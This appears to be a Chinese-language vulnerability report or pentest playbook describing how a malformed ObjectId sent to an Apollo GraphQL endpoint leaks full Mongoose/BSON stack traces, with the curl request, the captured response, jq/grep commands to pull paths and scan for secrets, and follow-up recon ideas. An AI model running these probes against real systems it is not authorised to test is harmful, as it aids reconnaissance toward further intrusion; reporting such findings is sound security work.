# PWA Apollo GraphQL /graphql —— 非法 ObjectId 触发 Mongoose/BSON 栈泄露

## 0. 结论先行
Apollo Server 未做生产化 formatError，把 Mongoose 驱动层异常原样放进
`errors[].extensions.exception`，其中 `reason.stack` 是**完整 Node 栈**：
绝对部署路径、node_modules 内 bson/mongoose 源码文件+行号、内部模型/集合名。
需要一枚**普通**已登录账号 JWT；匿名被 UNAUTHENTICATED 拦截。

分级参考：低危 / CWE-209（生成错误信息中包含敏感信息），
因为实测未见 DB 连接串、环境变量、内网地址；价值在侦察（源码布局、依赖版本、模型名）。

## 1. 前置
- 目标为 PWA 形态前端 + Apollo/Express 后端，入口 `POST https://<host>/graphql`
- 一个以 ObjectId 为入参的 query（常见：orderDetail / directOrderDetail / user…）
- 普通用户 JWT（PWA login mutation + 图片验证码）
- 直连：`curl --noproxy '*'` / python `requests(trust_env=False)`；串行 ≥2s

## 2. 请求（一击判定）
```bash
JWT='<PWA JWT>'
curl -sk --noproxy '*' -D - \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $JWT" \
  --data '{"query":"query{ orderDetail(orderId:\"ZZZNOPE000\"){ orderNo } }"}' \
  https://<PWA_HOST>/graphql | tee r.json
```

## 3. 命中响应（实测形态）
```json
{"errors":[{"message":"Cast to ObjectId failed for value \"ZZZNOPE000\" (type string) at path \"_id\" for model \"Order_261118\"","locations":[{"line":1,"column":8}],"path":["orderDetail"],"extensions":{"code":"INTERNAL_SERVER_ERROR","exception":{"stringValue":"\"ZZZNOPE000\"","kind":"ObjectId","value":"ZZZNOPE000","path":"_id","reason":{"stack":"/lottery-bot/node_modules/bson/src/error.ts:16\n    super(message);\n    ^\n\nBSONTypeError: Argument passed in must be a string of 12 bytes or a string of 24 hex characters or an integer\n    at null.BSONTypeError (/lottery-bot/node_modules/bson/src/error.ts:16:5)\n    at null.ObjectId (/lottery-bot/node_modules/bson/src/objectid.ts:88:15)\n    at castObjectId (/lottery-bot/node_modules/mongoose/lib/cast/objectid.js:24:12)\n    at ObjectId.SchemaType._castForQuery (/lottery-bot/node_modules/mongoose/lib/schematype.js:1614:15)\n    at cast (/lottery-bot/node_modules/mongoose/lib/cast.js:344:32)\n    at model.Query.Query.cast (/lottery-bot/node_modules/mongoose/lib/query.js:5085:12)","message":"Argument passed in must be a string of 12 bytes or a string of 24 hex characters or an integer"},"valueType":"string"}}}],"data":null}
```
HTTP 200（GraphQL 把异常包在 200 里），响应头 `server: nginx` / `X-Powered-By: Express`。

## 4. 阴性对照（必做）
去掉 `Authorization` 头，同一 query：
```json
{"errors":[{"message":"Unauthorized","extensions":{"code":"UNAUTHENTICATED","response":{"statusCode":401}}}]}
```
→ 需要登录态。若匿名也回 stack，则升级为未授权信息泄露。

## 5. 取料
```bash
jq -r '.errors[0].message' r.json
jq -r '.errors[0].extensions.exception.reason.stack' r.json \
  | grep -oE '/[A-Za-z0-9_.-]+(/[A-Za-z0-9_.-]+)+' | sort -u
# 部署根：/lottery-bot
# 依赖指纹：node_modules/{bson,mongoose}/... 的文件名+行号
```

## 6. 影响边界检索（定级用）
```bash
jq -r '.errors[0].extensions.exception.reason.stack' r.json \
  | grep -nEi 'mongodb://|process\.env|password|secret|AKIA|[0-9]{1,3}(\.[0-9]{1,3}){3}(:[0-9]+)?'
```
本次只命中 `/lottery-bot` 与 node_modules 路径、模型名 `Order_261118`
（历史产物另有 `DirectOrder_261118`、`SchemeMeter`）。
未出现 DB 连接串 / 环境变量 / 内网 host:port ⇒ 维持低危。

## 7. 多镜像确认（同一条报告内作为附加证据）
同后端常挂多台前端镜像域名（本例三台 PWA 同源），对第二台发同一请求，
若 stack 文本逐字相同 ⇒ 共享同一构建，说明不是单机配置失误。

## 8. 常见失败原因
| 现象 | 原因 | 处置 |
|---|---|---|
| body 空 / 假 200 | 走了平台代理 | `--noproxy '*'` / `trust_env=False` |
| 只有 message 无 stack | 已设 `NODE_ENV=production` + 自定义 `formatError` 剔除 exception | 此条不成立，换目标或换思路 |
| message 是 `Argument passed in must be a string...` 但无绝对路径 | 错误工厂被包装，stack 被裁剪 | 换另一个模型字段再看 |
| 400/401 | JWT 过期或该字段不在 schema | 重新登录 / 用 introspection 或前端 bundle 找真实字段名 |

## 9. 后续可复用点
- 部署根 + 依赖版本 → 定向比对 mongoose/bson/express/graphql 的已知问题；
- 内部模型名（Order_xxxxxx / DirectOrder_xxxxxx）与前端 GraphQL 字段对照，补全 schema 测绘；
- 绝对路径可判断是否容器化（/lottery-bot 这种极短根目录常见于单层镜像）。